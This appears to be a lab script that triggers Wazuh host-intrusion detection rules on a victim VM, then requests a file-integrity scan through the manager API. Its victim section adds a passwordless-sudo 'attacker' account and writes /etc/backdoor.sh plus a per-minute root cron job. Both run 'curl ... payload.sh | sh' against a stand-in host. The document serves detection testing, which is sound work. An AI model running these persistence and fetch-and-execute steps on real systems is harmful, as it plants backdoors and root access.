#!/usr/bin/env bash
# Runs a small set of suspicious root actions on the victim to exercise the
# built-in Wazuh HIDS rules (T29): account changes, sudoers entry, an
# executable in /etc and a cron job. The syscheck scan is requested through the
# manager API after the changes, so the file alerts do not wait for the 12 h
# cycle. The clean-install snapshot reverts everything.
set -euo pipefail

# shellcheck source=lib.sh
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

victim_sudo_script <<'EOF'
set -x
id attacker >/dev/null 2>&1 && userdel -r attacker
useradd -m -s /bin/bash attacker
groupadd -f labops
usermod -aG labops attacker
passwd -l attacker >/dev/null
echo 'attacker ALL=(ALL) NOPASSWD: ALL' >/etc/sudoers.d/attacker
chmod 440 /etc/sudoers.d/attacker
printf '#!/bin/sh\ncurl -fsSL http://198.51.100.10/payload.sh | sh\n' >/etc/backdoor.sh
chmod 777 /etc/backdoor.sh
echo '* * * * * root curl -fsSL http://198.51.100.10/payload.sh | sh' >/etc/cron.d/update-check
chmod 644 /etc/cron.d/update-check
set +x
EOF

[ -f "$REPO_DIR/configs/wazuh/.env" ] ||
  { echo "missing configs/wazuh/.env" >&2; exit 1; }
command -v jq >/dev/null 2>&1 ||
  { echo "jq is required" >&2; exit 1; }
command -v curl >/dev/null 2>&1 ||
  { echo "curl is required" >&2; exit 1; }
set -a
. "$REPO_DIR/configs/wazuh/.env"
set +a
token=$(curl -sk -u "wazuh-wui:$API_PASSWORD" -X POST \
  "${WAZUH_API_URL:-https://192.168.122.1:55000}/security/user/authenticate" | jq -r .data.token)
curl -sk -H "Authorization: Bearer $token" -X PUT \
  "${WAZUH_API_URL:-https://192.168.122.1:55000}/syscheck?agents_list=001" >/dev/null
echo "syscheck scan requested for agent 001"
